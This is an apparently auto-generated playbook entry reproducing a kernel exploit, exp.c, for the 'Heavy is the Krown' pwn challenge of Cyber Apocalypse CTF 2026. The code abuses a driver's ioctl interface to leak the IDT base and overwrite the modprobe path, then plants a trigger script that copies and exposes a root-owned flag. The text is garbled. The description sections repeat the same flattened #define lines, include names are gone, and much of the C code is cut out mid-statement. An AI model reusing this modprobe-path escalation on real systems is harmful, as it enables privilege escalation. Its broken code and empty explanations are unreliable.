# exp

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6184C1FBAF6A8FF2`
> Repository: hackthebox/cyber-apocalypse-ctf-2026
> Original path: pwn/Heavy is the Krown/htb/exp.c
> Source: https://github.com/hackthebox/cyber-apocalypse-ctf-2026/blob/9f0a3510866870cff3447ad1a21645c1c911d753/pwn/Heavy%20is%20the%20Krown/htb/exp.c
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** Cyber Apocalypse CTF 2026
**Difficulty:** 

## Description

define _GNU_SOURCE include  include  include  include  include  include  include  include  define KROWN_MAGIC 0x4B define KROWN_FORGE_CROWN   _IOWR(KROWN_MAGIC, 0, struct krown_req) define KROWN_FORGE_SEAL    _IOWR(KROWN_MAGIC, 1, struct krown_req) define KROWN_BREAK         _IOW(KROWN_MAGIC, 2, struct krown_req) define KROWN_BIND          _IOW(KROWN_MAGIC, 3, struct krown_req) define KROWN_EXAMINE       _IOWR(KROWN_MAGIC, 5, struct krown_req) define KROWN_IMPRESS       _IOW(KROWN_MAGIC, 6, struct krown_req) define KROWN_WITNESS       _IOWR(KROWN_MAGIC, 7, struct krown_req) define KROWN_INSCRIBE      _IOW(KROWN_MAGIC, 8, struct krown_req)

## Concept

define _GNU_SOURCE include  include  include  include  include  include  include  include  define KROWN_MAGIC 0x4B define KROWN_FORGE_CROWN   _IOWR(KROWN_MAGIC, 0, struct krown_req) define KROWN_FORGE_SEAL    _IOWR(KROWN_MAGIC, 1, struct krown_req) define KROWN_BREAK         _IOW(KROWN_MAGIC, 2, struct krown_req) define KROWN_BIND          _IOW(KROWN_MAGIC, 3, struct krown_req) define KROWN_EXAMINE       _IOWR(KROWN_MAGIC, 5, struct krown_req) define KROWN_IMPRESS       _IOW(KROWN_MAGIC, 6, struct krown_req) define KROWN_WITNESS       _IOWR(KROWN_MAGIC, 7, struct krown_req) define KROWN_INSCRIBE      _IOW(KROWN_MAGIC, 8, struct krown_req)

## Objective

Use the documented exp script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- exp
- binary_exploitation

## Phases

### analysis: Review the documented script

define _GNU_SOURCE include  include  include  include  include  include  include  include  define KROWN_MAGIC 0x4B define KROWN_FORGE_CROWN   _IOWR(KROWN_MAGIC, 0, struct krown_req) define KROWN_FORGE_SEAL    _IOWR(KROWN_MAGIC, 1, struct krown_req) define KROWN_BREAK         _IOW(KROWN_MAGIC, 2, struct krown_req) define KROWN_BIND          _IOW(KROWN_MAGIC, 3, struct krown_req) define KROWN_EXAMINE       _IOWR(KROWN_MAGIC, 5, struct krown_req) define KROWN_IMPRESS       _IOW(KROWN_MAGIC, 6, struct krown_req) define KROWN_WITNESS       _IOWR(KROWN_MAGIC, 7, struct krown_req) define KROWN_INSCRIBE      _IOW(KROWN_MAGIC, 8, struct krown_req)

**Expected:** The script's inputs and assumptions match the target.

### exploitation: exp

Run the documented exp script with challenge-specific values.

```c
#define _GNU_SOURCE
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 

#define KROWN_MAGIC 0x4B
#define KROWN_FORGE_CROWN   _IOWR(KROWN_MAGIC, 0, struct krown_req)
#define KROWN_FORGE_SEAL    _IOWR(KROWN_MAGIC, 1, struct krown_req)
#define KROWN_BREAK         _IOW(KROWN_MAGIC, 2, struct krown_req)
#define KROWN_BIND          _IOW(KROWN_MAGIC, 3, struct krown_req)
#define KROWN_EXAMINE       _IOWR(KROWN_MAGIC, 5, struct krown_req)
#define KROWN_IMPRESS       _IOW(KROWN_MAGIC, 6, struct krown_req)
#define KROWN_WITNESS       _IOWR(KROWN_MAGIC, 7, struct krown_req)
#define KROWN_INSCRIBE      _IOW(KROWN_MAGIC, 8, struct krown_req)

struct krown_req {
    int id;
    int index;
    unsigned long offset;
    unsigned long size;
    unsigned long ptr_val;
    char data[256];
};

static int fd;

static int forge_crown(void) {
    struct krown_req req = {0};
    if (ioctl(fd, KROWN_FORGE_CROWN, &req) ptr");
        return 1;
    }
    printf("[+] C2->ptr set to IDT base\n");

    uint8_t idt_buf[256];
    memset(idt_buf, 0, sizeof(idt_buf));
    if (witness(C2, 0, sizeof(idt_buf), idt_buf) ptr (modprobe)");
        return 1;
    }

    const char *script = "/home/x\x00";
    if (inscribe(C2, 0, 8, script)  /home/flag.txt\n"
        "chmod 666 /home/flag.txt\n";
    write(f, payload, strlen(payload));
    close(f);

    int t = open("/home/trigger", O_WRONLY | O_CREAT | O_TRUNC, 0755);
    if (t  0) {
        waitpid(pid, NULL, 0);
    }

    int flagfd = open("/home/flag.txt", O_RDONLY);
    if (flagfd  0) {
        flag[n] = 0;
        printf("[+] FLAG: %s\n", flag);
    } else {
        printf("[-] failed to read flag\n");
    }
    close(flagfd);
    return 0;
}
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `hackthebox/cyber-apocalypse-ctf-2026`
- Path: `pwn/Heavy is the Krown/htb/exp.c`
- Commit: `9f0a3510866870cff3447ad1a21645c1c911d753`
- URL: https://github.com/hackthebox/cyber-apocalypse-ctf-2026/blob/9f0a3510866870cff3447ad1a21645c1c911d753/pwn/Heavy%20is%20the%20Krown/htb/exp.c

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
